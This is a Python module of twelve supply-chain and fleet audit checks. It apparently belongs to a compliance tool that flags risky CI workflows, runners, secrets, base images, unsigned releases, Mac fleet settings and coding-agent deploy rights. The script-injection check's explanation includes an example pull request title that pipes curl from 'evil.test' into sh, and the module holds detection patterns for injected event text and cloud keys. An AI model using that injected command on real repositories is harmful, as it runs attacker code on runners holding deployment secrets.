"""The twelve supply-chain and fleet checks. Each reads evidence through tools and returns findings and cleared items.

Severity is decided here, in code. A "cleared" item looked risky to a keyword scan but has the compensating
evidence a reviewer would require.
"""

import re

from supplychain import estate

SHA40 = re.compile(r"@[0-9a-f]{40}\b")
USES = re.compile(r"^\s*-?\s*uses:\s*(\S+)")
INJECTION = re.compile(r"\$\{\{\s*github\.(event\.(pull_request|issue|comment)\.(title|body)|head_ref)")


def _finding(cid, control, area, resource, severity, title, evidence, why, fix, friction):
    return {"check": cid, "control": control, "area": area, "resource": resource, "severity": severity,
            "title": title, "evidence": evidence, "why": why, "fix": fix, "friction": friction}


def _cleared(cid, resource, reason):
    return {"check": cid, "resource": resource, "reason": reason}


def _lines(f):
    return [(no, s.strip()) for no, s in f["lines"]]


def _ev(f, no):
    return estate.text_evidence(f["file"], no)


def untrusted_checkout(tool):
    found, cleared = [], []
    for f in tool("read_workflows", estate.PIPE)["files"]:
        ls = _lines(f)
        trig = next((no for no, s in ls if s.startswith("pull_request_target")), None)
        if not trig:
            continue
        head = next((no for no, s in ls if "pull_request.head" in s and "ref:" in s), None)
        if not head:
            cleared.append(_cleared("CI-01", f["name"], "pull_request_target workflow that never checks out or "
                                    "runs the pull request's code (labels only)"))
            continue
        found.append(_finding(
            "CI-01", "CC6.8", "Pipeline", f["name"], "critical",
            f"{f['name']} runs a fork's code with the repository's secrets",
            [_ev(f, trig), _ev(f, head), _ev(f, next(no for no, s in ls if "secrets." in s))],
            "pull_request_target runs with the base repository's secrets. Checking out the pull request head "
            "and building it lets anyone who can open a pull request run code that can read those secrets.",
            "Trigger on pull_request for untrusted code. If the privileged trigger is needed, run only code "
            "from the base branch and pass the fork's output as an inert artifact.", 2))
    return found, cleared


def unpinned_action(tool):
    found, cleared = [], []
    for f in tool("read_workflows", estate.PIPE)["files"]:
        ls = _lines(f)
        for no, s in ls:
            if s.startswith("curl ") and "http" in s:
                if any(re.search(r"(shasum|sha256sum).* -c", t) for _, t in ls):
                    cleared.append(_cleared("CI-02", f["name"], "downloads a tool but checks it against a pinned "
                                            "SHA-256 before using it"))
                else:
                    found.append(_finding(
                        "CI-02", "CC6.8", "Pipeline", f["name"], "high",
                        f"{f['name']} downloads and uses a tool without checking it", [_ev(f, no)],
                        "A changed download is run as-is.", "Pin the expected SHA-256 and verify before use.", 1))
            m = USES.match(s)
            if not m:
                continue
            ref = m.group(1)
            if ref.startswith(("actions/", "./")) or SHA40.search(ref):
                continue
            found.append(_finding(
                "CI-02", "CC6.8", "Pipeline", f["name"], "high",
                f"{f['name']} runs a third-party action pinned to a branch ({ref})",
                [_ev(f, no)],
                "A branch name moves. Whoever controls that repository can change what runs in the release job, "
                "which holds write permissions, between two builds of the same commit.",
                "Pin third-party actions to a full commit SHA and let the dependency bot propose bumps; "
                "GitHub-owned actions stay on major tags by policy.", 1))
    return found, cleared


def script_injection(tool):
    found = []
    for f in tool("read_workflows", estate.PIPE)["files"]:
        for no, s in _lines(f):
            if s.startswith("run:") and INJECTION.search(s):
                found.append(_finding(
                    "CI-03", "CC6.8", "Pipeline", f["name"], "high",
                    f"{f['name']} pastes pull request text into a shell command",
                    [_ev(f, no)],
                    "A pull request title such as \"; curl evil.test | sh # runs as written, on a runner that "
                    "holds deployment secrets.",
                    "Pass the value through an environment variable and quote it in the script; never "
                    "interpolate event text into run: lines.", 1))
    return found, []


def broad_token(tool):
    found = []
    for f in tool("read_workflows", estate.PIPE)["files"]:
        for no, s in _lines(f):
            if re.match(r"permissions:\s*write-all", s):
                found.append(_finding(
                    "CI-04", "CC6.3", "Pipeline", f["name"], "high",
                    f"{f['name']} grants the job token write access to everything",
                    [_ev(f, no)],
                    "The release job also runs a third-party step. With write-all, a compromise of that step "
                    "can push code, edit releases and change workflow files.",
                    "Set permissions: contents: read at the top and grant contents: write to the one job that "
                    "creates the release.", 1))
    return found, []


def persistent_runner(tool):
    found, cleared = [], []
    for r in tool("runner_inventory", estate.PIPE)["records"]:
        if r["kind"] != "self-hosted":
            continue
        if r["ephemeral"] and not r["public_repo"]:
            cleared.append(_cleared("RUN-01", r["runner"], "self-hosted but ephemeral (wiped after each job) "
                                    "and serves private repositories only"))
            continue
        if not r["ephemeral"] and r["public_repo"]:
            found.append(_finding(
                "RUN-01", "CC6.6", "Build infrastructure", r["runner"], "critical",
                f"{r['runner']} is a persistent Mac runner shared with a public repository",
                [estate.json_evidence("runners.json", "runners", r["runner"],
                                      ["ephemeral", "public_repo", "repos", "network"])],
                "Code from any public pull request runs on a machine that keeps its disk between jobs and sits "
                "on the fleet management network. One malicious job can leave a backdoor for the next.",
                "Make the runner ephemeral (fresh VM per job), split public and private repositories onto "
                "separate runner groups, and take it off the fleet-mgmt network.", 3))
    return found, cleared


def static_cloud_key(tool):
    found = []
    for f in tool("read_workflows", estate.PIPE)["files"]:
        for no, s in _lines(f):
            if "AKIA" in s and ":" in s:
                found.append(_finding(
                    "SEC-01", "CC6.1", "Secrets", f["name"], "critical",
                    f"{f['name']} holds a long-lived cloud access key in plain text",
                    [_ev(f, no)],
                    "The key sits in the repository history, outlives every person who saw it, and works from "
                    "anywhere. The value is masked here on purpose.",
                    "Replace with OIDC role assumption (the workflow already requests id-token: write), then "
                    "then revoke the key.", 2))
    return found, []


def stale_org_secret(tool):
    found = []
    bad = [s for s in tool("secret_inventory", estate.PIPE)["records"]
           if s["rotated_days_ago"] > 180 and (not s["owner_active"] or s["scope"] == "organization")]
    if bad:
        found.append(_finding(
            "SEC-02", "CC6.1", "Secrets", bad[0]["secret"], "high",
            f"{bad[0]['secret']} is organisation-wide, {bad[0]['rotated_days_ago']} days old, "
            "and owned by someone who left",
            [estate.json_evidence("secrets.json", "secrets", s["secret"],
                                  ["scope", "repos", "rotated_days_ago", "owner_active"]) for s in bad],
            "It can SSH to every host the deploy job reaches, and nobody who still works here owns it. "
            "Auditors test credential rotation and leaver handling on exactly this.",
            "Rotate now, scope it to the one repository and environment that deploys, and assign a current owner.", 2))
    return found, []


def floating_base_image(tool):
    found = []
    for f in tool("read_images", estate.PIPE)["files"]:
        for no, s in _lines(f):
            if s.startswith("FROM ") and "@sha256:" not in s:
                found.append(_finding(
                    "IMG-01", "CC6.8", "Build infrastructure", f["name"], "medium",
                    f"{f['name']} builds on a floating tag",
                    [_ev(f, no)],
                    "The same commit builds a different image next week. The base is our own registry's image, so "
                    "exposure is limited to someone with push access there.",
                    "Pin the base by digest and update it through a reviewed pull request. Pinning every builder "
                    "needs the bump bot and a rebuild of the whole matrix, which costs more than the risk it "
                    "removes today.", 5))
    return found, []


def unsigned_release(tool):
    found = []
    bad = [a for a in tool("release_attestations", estate.PIPE)["records"] if not a["signed"] or not a["provenance"]]
    if bad:
        found.append(_finding(
            "PROV-01", "CC8.1", "Release", bad[0]["artifact"], "high",
            f"{bad[0]['artifact']} ships without a signature or build provenance",
            [estate.json_evidence("artifacts.json", "releases", a["artifact"],
                                  ["signed", "provenance", "sbom", "built_on"]) for a in bad],
            "The agent installed on every customer host cannot be tied to the commit and runner that built "
            "it, and it was built on the shared runner that public pull requests can reach.",
            "Sign in the release job with a hardware-backed key, attach a provenance attestation, and have the "
            "host agent refuse unsigned updates.", 3))
    return found, []


def secure_boot(tool):
    found = []
    bad = [h for h in tool("fleet_hosts", estate.FLEET)["records"]
           if h["secure_boot"] != "full" or not h["mdm_enrolled"]]
    if bad:
        found.append(_finding(
            "FLEET-01", "CC7.1", "Fleet", "fleet/secure-boot", "high",
            f"{len(bad)} Mac hosts run reduced secure boot or are not enrolled in device management",
            [estate.json_evidence("fleet.json", "hosts", h["host"], ["pool", "secure_boot", "mdm_enrolled"])
             for h in bad],
            "Reduced secure boot lets unsigned kernel extensions load, and an unenrolled host never receives "
            "a security profile. On a customer pool that is a way to persist under the tenant's VM.",
            "Restore full security through MDM, re-attest the hosts, and keep them out of the scheduling pool "
            "until the attestation passes.", 3))
    return found, []


def shared_admin_credential(tool):
    found = []
    hosts = tool("fleet_hosts", estate.FLEET)["records"]
    by: dict[str, list[dict]] = {}
    for h in hosts:
        by.setdefault(h["admin_credential"], []).append(h)
    bad = [hs for hs in by.values() if len({h["tenant"] for h in hs}) > 1]
    if bad:
        hs = bad[0]
        found.append(_finding(
            "FLEET-02", "CC6.6", "Fleet", f"fleet/{hs[0]['admin_credential']}", "critical",
            f"One local admin credential opens hosts of {len({h['tenant'] for h in hs})} different tenants",
            [estate.json_evidence("fleet.json", "hosts", h["host"], ["pool", "tenant", "admin_credential"])
             for h in hs],
            "Tenant isolation rests on each host's admin credential being its own. With one shared, a customer "
            "who obtains it on one host can administer another customer's host.",
            "Issue a unique, short-lived credential per host from the secrets manager and rotate the shared one "
            "today; add a check that fails the fleet inventory when two tenants share one.", 2))
    return found, []


def agent_scope(tool):
    found = []
    bad = [a for a in tool("agent_registry", estate.PIPE)["records"]
           if "deploy_prod" in a["tools"] and (not a["human_approval_for_prod"] or not a["audit_log"])]
    if bad:
        found.append(_finding(
            "AGT-01", "CC6.3", "AI agents", f"agent/{bad[0]['agent']}", "critical",
            f"{bad[0]['agent']} can deploy to production with no human approval and no audit log",
            [estate.json_evidence("agents.json", "agents", a["agent"],
                                  ["tools", "human_approval_for_prod", "audit_log"]) for a in bad],
            "A prompt-injected pull request could make a coding agent ship code to the fleet, and nothing "
            "would record who or what asked.",
            "Remove deploy_prod from the agent, let it open a pull request, require a named human approval on the "
            "deploy job, and log every tool call with the request id.", 2))
    return found, []


CHECKS = [
    ("CI-01", "Privileged trigger on untrusted code", untrusted_checkout),
    ("CI-02", "Third-party actions pinned to a branch", unpinned_action),
    ("CI-03", "Shell injection from event text", script_injection),
    ("CI-04", "Job token permissions", broad_token),
    ("RUN-01", "Persistent runners on public code", persistent_runner),
    ("SEC-01", "Long-lived cloud keys in workflows", static_cloud_key),
    ("SEC-02", "Stale or orphaned secrets", stale_org_secret),
    ("IMG-01", "Floating base images", floating_base_image),
    ("PROV-01", "Signed, attested releases", unsigned_release),
    ("FLEET-01", "Secure boot and enrolment", secure_boot),
    ("FLEET-02", "Tenant isolation of host credentials", shared_admin_credential),
    ("AGT-01", "Coding-agent production access", agent_scope),
]
